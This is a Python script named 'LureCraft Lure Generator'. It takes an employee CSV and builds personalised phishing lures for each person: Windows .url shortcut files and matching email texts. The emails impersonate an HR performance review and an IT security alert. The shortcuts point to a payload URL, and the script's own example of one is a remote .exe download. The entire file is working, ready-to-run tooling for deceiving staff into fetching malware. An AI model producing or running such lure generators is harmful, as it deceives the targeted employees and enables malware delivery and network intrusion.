import argparse
import csv
import os

def get_templates():
    """
    Returns a dictionary of available lure templates.
    Each template contains a subject, body, and filename format.
    """
    templates = {
        'performance_review': {
            'subject': "Action Required: Your Q4 Performance Review",
            'body': """Hello {name},

Please review your Q4 performance report, which is now available online.
Access your personalized report using the link below.

Link: {url}

This is an automated message. Please contact HR if you have any questions.

Best regards,
Human Resources
""",
            'filename': "Q4_Performance_Review_{safe_name}.url"
        },
        'phishing_alert': {
            'subject': "SECURITY ALERT: Suspicious Activity Detected",
            'body': """Hello {name},

Our security system has detected a suspicious sign-in attempt on your account.
As a precaution, we recommend you immediately review your access logs via our secure portal.

Do NOT click any other links in suspicious emails. Use only the official link below to verify your account activity.

Secure Portal: {url}

If you do not recognize this activity, please change your password immediately.

Thank you,
IT Security Team
""",
            'filename': "Security_Alert_{safe_name}.url"
        }
    }
    return templates

def generate_lures(input_file, payload_url, template_name, output_dir):
    """
    Generates personalized lure files (.url and .email.txt) for each employee in a CSV.
    """
    templates = get_templates()
    if template_name not in templates:
        print(f"[!] Error: Template '{template_name}' not found.")
        print(f"Available templates: {', '.join(templates.keys())}")
        return

    template = templates[template_name]

    if not os.path.exists(output_dir):
        print(f"[+] Creating output directory: {output_dir}")
        os.makedirs(output_dir)

    try:
        with open(input_file, 'r', encoding='utf-8') as f:
            reader = csv.DictReader(f)
            count = 0
            for row in reader:
                name = row.get('Name')
                if not name:
                    continue

                # Sanitize name for use in a filename
                safe_name = "".join(c for c in name if c.isalnum() or c in (' ', '_')).rstrip()
                safe_name = safe_name.replace(' ', '_')

                # --- Generate .url file ---
                url_filename = template['filename'].format(safe_name=safe_name)
                url_filepath = os.path.join(output_dir, url_filename)
                url_content = f"[InternetShortcut]\\nURL={payload_url}\\n"
                with open(url_filepath, 'w') as url_file:
                    url_file.write(url_content)

                # --- Generate .email.txt file ---
                email_filename = url_filename.replace('.url', '.email.txt')
                email_filepath = os.path.join(output_dir, email_filename)
                email_subject = template['subject'].format(name=name)
                email_body = template['body'].format(name=name, url=payload_url)
                email_content = f"Subject: {email_subject}\\n---\\n{email_body}"
                with open(email_filepath, 'w') as email_file:
                    email_file.write(email_content)

                count += 1

            print(f"[+] Successfully generated {count} lures in '{output_dir}'.")

    except FileNotFoundError:
        print(f"[!] Error: The input file '{input_file}' was not found.")
    except Exception as e:
        print(f"[!] An unexpected error occurred: {e}")


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description="LureCraft Lure Generator")
    parser.add_argument('--input-file', required=True, help="Path to the employee CSV file (e.g., test_output.csv).")
    parser.add_argument('--payload-url', required=True, help="The URL to embed in the .url files (e.g., http://your-server/download/payload.exe).")
    parser.add_argument('--template', required=True, help="The name of the lure template to use (e.g., performance_review, phishing_alert).")
    parser.add_argument('--output-dir', required=True, help="The directory to save the generated lure files.")

    args = parser.parse_args()

    generate_lures(args.input_file, args.payload_url, args.template, args.output_dir)
